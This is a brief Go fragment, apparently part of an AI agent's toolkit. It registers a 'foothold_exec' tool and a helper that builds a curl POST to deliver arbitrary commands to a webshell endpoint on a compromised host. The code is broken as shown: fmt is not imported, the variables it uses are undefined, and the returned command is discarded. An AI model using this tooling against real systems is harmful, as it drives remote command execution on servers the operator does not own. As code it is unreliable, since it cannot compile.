package agent
import "github.com/Autumn-27/artex/db"
func footholdExec() {
 writeTool("foothold_exec", func() { buildWebshellCommand(endpoint, param, command, timeout) })
}
func buildWebshellCommand(endpoint, param, command string, timeout int) string {
 return fmt.Sprintf("curl -sS --max-time %d -X POST --data-urlencode %s %s", timeout, param+"="+command, endpoint)
}
